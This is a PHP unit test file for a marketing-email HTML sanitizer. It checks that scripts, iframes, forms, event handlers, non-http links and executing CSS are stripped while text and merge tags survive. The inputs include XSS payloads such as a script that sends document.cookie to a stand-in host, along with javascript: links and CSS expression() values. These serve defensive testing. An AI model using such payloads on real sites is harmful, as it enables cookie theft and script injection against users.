<?php

namespace Tests\Unit;

use App\Support\MarketingHtmlSanitizer;
use Tests\TestCase;

/**
 * Template HTML must arrive in the mailbox without anything that can execute.
 */
class MarketingHtmlSanitizerTest extends TestCase
{
    private function clean(?string $html): string
    {
        return (new MarketingHtmlSanitizer())->clean($html);
    }

    public function test_executing_elements_are_removed_with_their_contents(): void
    {
        $html = $this->clean(
            '<p>Hello</p>'
            .'<script>fetch("https://evil.test/?c="+document.cookie)</script>'
            .'<style>p{display:none}</style>'
            .'<iframe src="https://evil.test"></iframe>'
            .'<form action="https://evil.test"><input name="a"></form>'
        );

        $this->assertStringContainsString('<p>Hello</p>', $html);

        foreach (['script', 'style', 'iframe', 'form', 'input', 'evil.test', 'document.cookie', 'display:none'] as $forbidden) {
            $this->assertStringNotContainsString($forbidden, $html);
        }
    }

    public function test_inline_event_handlers_are_dropped_even_on_allowed_tags(): void
    {
        $html = $this->clean('<a href="https://ok.test" onclick="steal()" onmouseover="steal2()">Read</a>');

        $this->assertStringNotContainsString('onclick', $html);
        $this->assertStringNotContainsString('onmouseover', $html);
        $this->assertStringContainsString('href="https://ok.test"', $html);
        $this->assertStringContainsString('>Read</a>', $html);
    }

    public function test_a_non_http_link_is_dropped_but_the_text_survives(): void
    {
        $this->assertStringNotContainsString('javascript:', $this->clean('<a href="javascript:steal()">Pay now</a>'));
        $this->assertStringNotContainsString('data:text/html', $this->clean('<a href="data:text/html;base64,PHNjcmlwdD54PC9zY3JpcHQ+">Open</a>'));
        $this->assertStringNotContainsString('//evil.test', $this->clean('<a href="//evil.test">Relative</a>'));

        // The attribute goes, the words the reader sees stay.
        $this->assertStringContainsString('>Pay now</a>', $this->clean('<a href="javascript:steal()">Pay now</a>'));
    }

    public function test_style_values_that_fetch_or_execute_are_removed(): void
    {
        $html = $this->clean(
            '<p style="color:#333">Fine</p>'
            .'<p style="background:url(javascript:steal())">Bad</p>'
            .'<p style="behavior:url(x.htc)">Bad</p>'
            .'<p style="width:expression(alert(1))">Bad</p>'
        );

        $this->assertStringContainsString('style="color:#333"', $html);
        $this->assertStringNotContainsString('expression(', $html);
        $this->assertStringNotContainsString('behavior:', $html);
        $this->assertStringNotContainsString('javascript:', $html);
    }

    public function test_a_pasted_word_export_keeps_its_text(): void
    {
        // Unwrapping a harmless tag must not swallow the sentence inside it.
        $html = $this->clean('<font face="Calibri"><p>Quarterly <b>report</b> attached.</p></font>');

        $this->assertStringNotContainsString('font', $html);
        $this->assertStringContainsString('Quarterly <b>report</b> attached.', $html);
    }

    public function test_merge_tags_survive_sanitizing(): void
    {
        // Substitution happens after sanitizing, so a tag must survive this pass.
        $html = $this->clean('<p>Hi {{name}}, your quote for {{company}} is ready.</p>');

        $this->assertStringContainsString('{{name}}', $html);
        $this->assertStringContainsString('{{company}}', $html);
    }

    public function test_the_reported_removals_name_what_was_taken_out(): void
    {
        $result = (new MarketingHtmlSanitizer())->sanitize(
            '<div><script>x()</script><a onclick="y()" href="https://ok.test">z</a></div>'
        );

        $this->assertContains('script', $result['removed']);
        $this->assertContains('a@onclick', $result['removed']);
        $this->assertNotContains('div', $result['removed']);
        $this->assertNotContains('a@href', $result['removed']);
    }

    public function test_an_empty_body_stays_empty(): void
    {
        $this->assertSame('', $this->clean('   '));
        $this->assertSame('', $this->clean(null));
    }
}
